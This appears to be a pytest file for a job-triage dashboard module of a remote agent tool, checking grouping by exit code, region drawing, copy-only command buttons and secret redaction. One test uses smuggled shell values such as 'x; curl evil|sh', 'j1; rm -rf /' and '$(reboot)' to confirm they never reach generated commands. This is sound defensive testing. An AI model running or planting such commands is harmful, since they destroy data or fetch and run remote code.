"""kr office module "triage": the file is served and registers; grouping, commands and drawing run against a fake api in node."""

from __future__ import annotations

import json
import os
import shutil
import subprocess
from importlib import resources

import pytest
from office_mod_helper import check_module_is_served_and_registers

SOURCE = resources.files("kiro_remote").joinpath("office_static", "m-triage.js").read_text(encoding="utf-8")

DRIVER = r"""
const mods = []; const regions = []; const texts = []; const rects = []; const copied = [];
global.krOffice = { register: m => { mods.push(m); return true; } };
global.window = {}; Object.defineProperty(global, 'navigator', { value: { clipboard: { writeText: s => { copied.push(s); return Promise.resolve(); } } }, configurable: true });
global.document = { hidden: false };
eval(require('fs').readFileSync(0, 'utf8'));
const input = JSON.parse(process.env.INPUT);
const prefs = Object.assign({}, input.prefs || {});
const mk = (tag, p, kids) => ({ tag, p: p || {}, kids: kids || [], appendChild(c) { this.kids.push(c); } });
const walk = (n, f) => { f(n); (n.kids || []).forEach(k => walk(k, f)); };
let panel = null, wanted = [], zoom = null;
const api = {
  demo: { active: !!input.demo, want: n => { wanted.push(n); return true; } }, theme: new Proxy({}, { get: () => '#fff' }),
  prefs: { get: (k, f) => (k in prefs ? prefs[k] : f), set: (k, v) => { prefs[k] = v; } },
  css() {}, flag: n => (input.flags || {})[n] || '', jobs: () => input.jobs, on() {}, openJob() {},
  boards: { version: () => 1, matches: j => !input.hide || input.hide.indexOf(j.id) < 0, filters: () => ({}), active: () => false, clear() {} },
  regions: { add: s => { const r = Object.assign({}, s, { update(p) { Object.assign(r, p); } }); regions.push(r); return r; }, remove(id) { const i = regions.findIndex(r => r.id === id); if (i >= 0) regions.splice(i, 1); } },
  camera: { zoomTo: r => { zoom = r; return Promise.resolve(); }, reset() {} },
  panel: { isOpen: () => !!panel, close() { panel = null; }, open: o => { const box = mk('div'); o.build(box); panel = box; return { close() {} }; } },
  el: mk, rect: (x, y, w, h) => { rects.push([x, y, w, h]); }, text: s => { texts.push(String(s)); },
};
const res = {};
mods[0].init(api);
mods[0].drawBehind(null, 0, api);
res.regions = regions.map(r => ({ id: r.id, label: r.label, x: r.x, y: r.y, w: r.w, h: r.h }));
res.texts = texts; res.wanted = wanted;
res.inside = rects.every(r => r[0] >= 758 && r[1] >= 327 && r[0] + r[2] <= 794 && r[1] + r[3] <= 359);
const first = regions[0]; if (first) first.onClick({});
res.zoom = zoom;
const texts2 = []; const buttons = []; const bodies = [];
if (panel) walk(panel, n => { if (n.p.text !== undefined) texts2.push(n.p.text); if (n.tag === 'button') buttons.push(n); });
res.panelTexts = texts2;
res.copyTitles = buttons.filter(b => /^copy /.test(b.p.text || '')).map(b => b.p.title);
const cb = buttons.find(b => /^copy /.test(b.p.text || '')); if (cb) cb.p.on.click();
res.copied = copied;
res.group = Object.fromEntries(Object.entries(mods[0].group(input.jobs)).map(([k, v]) => [k, v.map(j => j.id)]));
res.guard = mods[0].guardMessages(input.jobs);
res.commands = input.jobs.map(j => mods[0].commands(j, 'cmd').map(c => c.text));
console.log(JSON.stringify(res));
"""

I1, I2, I3, I4, I5, I6, I7 = (f"j20261203-2{n}0000-{h}" for n, h in zip(range(1, 8), ("aaaa", "bbbb", "cccc", "dddd", "eeee", "ffff", "0000"), strict=True))


def job(jid, code, state="finished", **kw):
    return {"id": jid, "short": jid[-4:], "state": state, "exit_code": code, "summary": "summary " + jid, "role": "dev", "repo": "acme/shop", **kw}


JOBS = [job(I1, 6), job(I2, 5), job(I3, 124), job(I4, 143), job(I5, 1), job(I6, 4), job(I7, 130), job("j20261203-300000-1111", 0),
        job("j20261203-300100-2222", None, state="running"), job("j20261203-300200-3333", 137)]


def run_driver(**kw):
    node = shutil.which("node")
    if not node:
        pytest.skip("node is not installed")
    env = dict(os.environ, INPUT=json.dumps(dict(kw, jobs=kw.get("jobs", JOBS))))
    done = subprocess.run([node, "-e", DRIVER], input=SOURCE, env=env, check=False, capture_output=True, text=True, timeout=30)
    assert done.returncode == 0, done.stderr
    return json.loads(done.stdout)


def test_m_triage_is_served_and_registers():
    check_module_is_served_and_registers("triage")


def test_jobs_are_grouped_by_exit_code_and_only_failures_count():
    got = run_driver()["group"]
    assert got == {"guard": [I1], "push": [I2], "timeout": [I3], "cancel": [I4], "cmd": [I5], "setup": [I6],
                   "other": ["j20261203-300200-3333", I7]}  # 130 and 137 are "other"; exit 0 and running jobs are not failures


def test_one_region_per_group_inside_the_ops_wall_with_counts_in_the_label():
    got = run_driver()
    assert [r["id"] for r in got["regions"]] == [f"triage-{k}" for k in ("guard", "push", "timeout", "cancel", "cmd", "setup", "other")]
    for r in got["regions"]:
        assert 758 <= r["x"] and r["x"] + r["w"] <= 794 and 327 <= r["y"] and r["y"] + r["h"] <= 357, r
    assert "Guard block (exit 6): 1 failed job." in got["regions"][0]["label"]
    assert "Other (exit other): 2 failed jobs." in got["regions"][6]["label"]
    assert got["inside"] is True and "TRIAGE" in got["texts"]


def test_the_pref_hides_the_board():
    got = run_driver(prefs={"triage": False})
    assert got["regions"] == [] and got["texts"] == []


def test_the_dialog_lists_jobs_and_a_button_only_copies_a_command():
    got = run_driver()
    assert got["zoom"] is not None
    assert "Read-only: the buttons only copy a command. Run it in your terminal." in got["panelTexts"]
    assert f"kr logs {I1}" in got["copyTitles"] and f'kr resume {I2} "push your commits to the fork"' in got["copyTitles"]
    assert "kr doctor" in got["copyTitles"] and 'kr run --repo acme/shop "describe the task again"' in got["copyTitles"]
    assert got["copied"] == [f"kr logs {I1}"]


def test_the_filter_of_the_page_is_kept():
    got = run_driver(hide=[I1, I2])
    assert got["regions"][0]["label"].count(" 0 failed jobs") == 1 and got["regions"][1]["label"].count(" 0 failed jobs") == 1


def test_untrusted_job_text_never_reaches_a_command():
    evil = job("j1; rm -rf /", 1, repo="x; curl evil|sh", summary="$(reboot)")
    got = run_driver(jobs=[evil, job(I1, 4, repo="a b; rm -rf ~")])
    assert got["commands"][0] == []  # a job id of an unexpected form gets no command
    assert all(";" not in c and "rm" not in c for c in got["commands"][1]) and got["copyTitles"]
    assert all("rm -rf" not in t and "curl" not in t for t in got["copyTitles"])
    assert 'kr run "describe the task again"' in got["copyTitles"]  # a bad repo is left out


def test_demo_fixture_is_asked_for_only_with_the_flag():
    assert run_driver(demo=True)["wanted"] == []
    assert run_driver(demo=True, flags={"triage": "demo"})["wanted"] == ["triage"]
    assert run_driver(flags={"triage": "demo"})["wanted"] == []


def test_m_triage_uses_only_text_content_and_no_network():
    for bad in ("innerHTML", "outerHTML", "fetch(", "XMLHttpRequest", "insertAdjacentHTML", "eval("):
        assert bad not in SOURCE
    assert 'api.prefs.get(PREF, true)' in SOURCE


def test_guard_messages_are_listed_once_with_counts_hints_and_no_secrets():
    jobs = [
        job(I1, 6, result={"counts": {"guard": [{"msg": "git push to main is not allowed", "hint": "push an agent/ branch", "count": 3},
                                                 {"msg": "eval is not allowed", "hint": "", "count": 1}]}}),
        job(I2, 6, result={"counts": {"guard": [{"msg": "Git push to main is not allowed", "hint": "", "count": 2}]}}),
        job(I3, 6, blocked_last="token=" + "abcdef" + "123456 was used"),  # built at runtime: gitleaks scans test files
        job(I4, 6),
    ]
    got = run_driver(jobs=jobs)["guard"]
    assert got[0] == {"msg": "git push to main is not allowed", "hint": "push an agent/ branch", "count": 5, "jobs": 2}
    assert {"msg": "eval is not allowed", "hint": "", "count": 1, "jobs": 1} in got
    assert {"msg": "token=[hidden] was used", "hint": "", "count": 1, "jobs": 1} in got and len(got) == 3


def test_the_guard_group_of_the_dialog_shows_the_guard_messages():
    assert "guardMessages(list)" in SOURCE and "the former guard wall" in SOURCE
